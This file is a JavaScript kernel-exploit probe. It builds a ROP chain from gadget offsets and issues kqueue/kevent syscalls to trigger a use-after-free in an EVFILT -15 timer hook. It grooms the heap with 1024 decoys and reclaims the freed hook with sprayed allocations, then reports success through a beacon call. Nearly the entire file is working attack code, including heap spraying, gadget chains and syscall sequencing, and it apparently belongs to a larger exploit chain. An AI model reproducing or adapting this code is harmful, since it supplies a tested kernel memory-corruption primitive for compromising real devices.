// probe255 — EVFILT -15 UAF proof by reclaiming the freed hook with a fresh
// -15 hook (same malloc(0x68), same M_KQUEUE type, same CPU -> LIFO).
//
// 1. kqueue K; arm 1024 decoy -15 one-shots + victim V last (short timer).
// 2. sleep; EV_DELETE V -> free(victim hook), victim task still queued.
// 3. kqueue Kp; EV_ADD|EV_ONESHOT ident P with a 99 s timer. Its malloc(0x68)
//    should reuse the just-freed victim hook and the kernel fills it with
//    valid ta_func/ta_context (thunk 0x80472120, knote P).
// 4. sleep 50 ms; non-blocking kevent(Kp). If the stale victim task ran on the
//    new hook, it calls 0x8051f980(kn_P) and P fires early -> event on Kp.
//
// Positive: poll returns >=1 with ident P (0x5151) while P's 99 s timer is
// still armed. Negative: 0 events.
const P255_DECOYS = 1024;
const P255_BATCH = 256;
const P255_VICTIM = 0x4141;
const P255_NEW = 0x5151;
const P255_NEW_BASE = 0x5100;
const P255_NEW_COUNT = 64;
const P255_NSEC_ARM = 2000000;   // 2.0 ms (past the 1 ms tick)
const P255_NSEC_TAIL = 50000000; // 50 ms

let P255_tsTimer, P255_tsArm, P255_tsLong, P255_tsZero, P255_tsTail, P255_ch, P255_del, P255_chP, P255_ev;

function poc_prepare() {
  P255_tsTimer = malloc(16);
  write64(P255_tsTimer, 0); write64(P255_tsTimer + 8, 200000);
  P255_tsArm = malloc(16);
  write64(P255_tsArm, 0); write64(P255_tsArm + 8, P255_NSEC_ARM);
  P255_tsLong = malloc(16);
  write64(P255_tsLong, 99); write64(P255_tsLong + 8, 0);
  P255_tsZero = malloc(16);
  write64(P255_tsZero, 0); write64(P255_tsZero + 8, 0);
  P255_tsTail = malloc(16);
  write64(P255_tsTail, 0); write64(P255_tsTail + 8, P255_NSEC_TAIL);
  P255_ch = malloc((P255_DECOYS + 1) * 0x20);
  for (let i = 0; i < P255_DECOYS + 1; i++) {
    const p = P255_ch + i * 0x20;
    write64(p, i === P255_DECOYS ? P255_VICTIM : 0x6000 + i);
    write16(p + 8, -15);
    write16(p + 10, 0x11); // EV_ADD | EV_ONESHOT
    write32(p + 12, 0);
    write64(p + 16, P255_tsTimer);
    write64(p + 24, 0);
  }
  P255_del = malloc(0x20);
  write64(P255_del, P255_VICTIM);
  write16(P255_del + 8, -15);
  write16(P255_del + 10, 0x2); // EV_DELETE
  write32(P255_del + 12, 0);
  write64(P255_del + 16, 0);
  write64(P255_del + 24, 0);
  P255_chP = malloc(P255_NEW_COUNT * 0x20);
  for (let i = 0; i < P255_NEW_COUNT; i++) {
    const p = P255_chP + i * 0x20;
    write64(p, P255_NEW_BASE + i);
    write16(p + 8, -15);
    write16(p + 10, 0x11); // EV_ADD | EV_ONESHOT
    write32(p + 12, 0);
    write64(p + 16, P255_tsLong);
    write64(p + 24, 0);
  }
  P255_ev = malloc(P255_NEW_COUNT * 0x20);
  for (let i = 0; i < P255_NEW_COUNT * 0x20; i++) write8(P255_ev + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const KQUEUE = S(0x1d2d0);
  const KEVENT = S(0x1b4b0);

  const calls = [];
  const slotFor = () => native_context.stage.backing + 0xc000 + (calls.length + 1) * 8;
  const kqK = (() => { const s = slotFor(); calls.push({ address: KQUEUE, args: [], tag: 'kqK' }); return s; })();

  const rawKevent = (kqSlot, change, nchanges, evlist, nevents, timeout, tag) => {
    const self = slotFor();
    calls.push({ raw: [
      t.pop_rax, 363, t.pop_rdi, kqSlot, MOV_EDI, t.pop_rsi, change,
      t.pop_rdx, nchanges, t.pop_rcx, evlist, t.pop_r8, nevents, t.pop_r9, timeout,
      KEVENT, t.pop_rdi, self, t.store_rax,
    ], tag });
  };

  for (let bt = 0; bt < P255_DECOYS / P255_BATCH; bt++) {
    rawKevent(kqK, P255_ch + bt * P255_BATCH * 0x20, P255_BATCH, 0, 0, 0, 'arm' + bt);
  }
  rawKevent(kqK, P255_ch + P255_DECOYS * 0x20, 1, 0, 0, 0, 'armVictim');
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [P255_tsArm, 0, 0, 0, 0, 0], tag: 'sleepArm' });
  rawKevent(kqK, P255_del, 1, 0, 0, 0, 'del');

  const kqP = (() => { const s = slotFor(); calls.push({ address: KQUEUE, args: [], tag: 'kqP' }); return s; })();
  rawKevent(kqP, P255_chP, P255_NEW_COUNT, 0, 0, 0, 'armP'); // 64 reclaim chances
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [P255_tsTail, 0, 0, 0, 0, 0], tag: 'sleepTail' });
  rawKevent(kqP, 0, 0, P255_ev, P255_NEW_COUNT, P255_tsZero, 'poll'); // non-blocking
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}

function poc_done() { return true; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (off) => stage_view.getUint32(base + 0xc000 + off, true);
  // poll result is the last raw call's stored rax (call index 8 -> result 9)
  const pollRet = g(12 * 8) | 0;
  let hit = -1, filter = 0, flags = 0;
  for (let i = 0; i < P255_NEW_COUNT; i++) {
    const o = P255_ev - base + i * 0x20;
    const lo = stage_view.getUint32(o, true), hi = stage_view.getUint32(o + 4, true);
    if (hi === 0 && lo >= P255_NEW_BASE && lo < P255_NEW_BASE + P255_NEW_COUNT) {
      hit = lo; filter = stage_view.getUint16(o + 8, true); flags = stage_view.getUint16(o + 10, true); break;
    }
  }
  beacon('P255', `poll=${pollRet}|hit=${hit < 0 ? 'none' : '0x' + hit.toString(16)}|filter=${filter}|flags=0x${flags.toString(16)}`);
}
